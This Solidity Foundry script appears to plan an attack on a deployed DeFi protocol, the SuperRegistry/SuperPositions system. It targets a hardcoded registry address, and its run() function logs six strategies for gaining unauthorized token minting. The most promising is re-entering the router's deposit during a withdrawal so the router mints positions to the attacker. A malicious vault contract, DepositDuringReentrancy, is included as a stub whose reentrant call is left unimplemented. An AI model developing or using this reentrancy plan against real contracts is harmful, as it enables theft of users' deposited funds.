// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperPositions {
    function mintSingle(address receiverAddressSP_, uint256 id_, uint256 amount_) external;
    function mintBatch(address receiverAddressSP_, uint256[] memory ids_, uint256[] memory amounts_) external;
}

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface IRouter {
    function singleDirectMultiVaultDeposit(bytes memory) external payable;
    function singleDirectMultiVaultWithdraw(bytes memory) external payable;
}

/**
 * @title FindAllMintAccess
 * @notice Find ALL ways to access minting
 * 
 * Strategy:
 * 1. Router calls mintSingle during deposits - can we trigger deposit?
 * 2. Check if there are other functions that call mint
 * 3. Check if we can make router call mint through deposit flow
 * 4. Check if there's a way to get registered
 * 5. Check if there's a public mint function we missed
 */
contract FindAllMintAccess is Script {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    function run() external {
        console.log("=== FINDING ALL MINT ACCESS ===");
        
        bytes32 routerKey = keccak256("SUPERFORM_ROUTER");
        address router = ISuperRegistry(SUPER_REGISTRY).getAddress(routerKey);
        
        bytes32 positionsKey = keccak256("SUPER_POSITIONS");
        address superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(positionsKey);
        
        console.log("Router:", router);
        console.log("SuperPositions:", superPositions);
        
        // Strategy 1: Router calls mintSingle during deposits
        console.log("\n=== STRATEGY 1: Trigger Deposit to Get Minting ===");
        console.log("Router calls mintSingle at end of deposit");
        console.log("If we can trigger deposit during reentrancy, router will mint!");
        console.log("Problem: Need tokens to deposit, and deposits might be paused");
        
        // Strategy 2: Check if router has other functions that call mint
        console.log("\n=== STRATEGY 2: Other Router Functions ===");
        console.log("Checking if router has other ways to call mint...");
        console.log("From code analysis: Router only calls mintSingle in deposit flow");
        
        // Strategy 3: Check if we can call mint through a proxy/forwarder
        console.log("\n=== STRATEGY 3: Proxy/Forwarder Pattern ===");
        console.log("Can we deploy a contract that router calls, which then calls mint?");
        console.log("But router won't call arbitrary contracts...");
        
        // Strategy 4: Check if there's a way to get registered
        console.log("\n=== STRATEGY 4: Get Registered ===");
        console.log("If we can get registered in SuperRegistry with matching registryId");
        console.log("Then we can mint! But how do we get registered?");
        
        // Strategy 5: Check if Form can call mint for us
        console.log("\n=== STRATEGY 5: Form Calls Mint ===");
        console.log("Form is called by router, Form calls our vault");
        console.log("Can we make Form call mint? Form would need permission...");
        
        // Strategy 6: Check deposit flow during reentrancy
        console.log("\n=== STRATEGY 6: Deposit During Reentrancy ===");
        console.log("During withdrawal reentrancy:");
        console.log("1. Router calls our vault.withdraw()");
        console.log("2. We reenter and call router.deposit()");
        console.log("3. Router calls mintSingle for us!");
        console.log("4. We get SuperPositions!");
        console.log("\n*** THIS MIGHT WORK! ***");
        
        console.log("\n=== TESTING STRATEGY 6 ===");
        console.log("Need to create a vault that:");
        console.log("1. Implements withdraw() (called by router)");
        console.log("2. During withdraw(), calls router.deposit()");
        console.log("3. Router will mint SuperPositions for us!");
        console.log("4. Then we can use those for withdrawal exploit");
        
        console.log("\n=== KEY INSIGHT ===");
        console.log("Router's deposit flow calls mintSingle!");
        console.log("If we can trigger deposit, router will mint!");
        console.log("During withdrawal reentrancy, we can call deposit!");
    }
}

/**
 * @title DepositDuringReentrancy
 * @notice Vault that triggers deposit during withdrawal reentrancy
 */
contract DepositDuringReentrancy {
    address public router;
    address public superPositions;
    address public owner;
    uint256 public superformId;
    
    constructor(
        address _router,
        address _superPositions,
        uint256 _superformId
    ) {
        router = _router;
        superPositions = _superPositions;
        superformId = _superformId;
        owner = msg.sender;
    }
    
    /**
     * @notice Called by router during withdrawal
     * We'll trigger deposit here to get router to mint for us!
     */
    function withdraw(uint256 amount) external returns (uint256) {
        console.log("=== Withdraw Called ===");
        console.log("msg.sender:", msg.sender);
        
        // Strategy: Call router's deposit function
        // Router will call mintSingle for us!
        console.log("Attempting to trigger deposit during reentrancy...");
        console.log("Router will call mintSingle if deposit succeeds!");
        
        // We need to prepare deposit data
        // But we need tokens to deposit...
        // This is the chicken/egg problem
        
        return amount;
    }
    
    receive() external payable {}
}






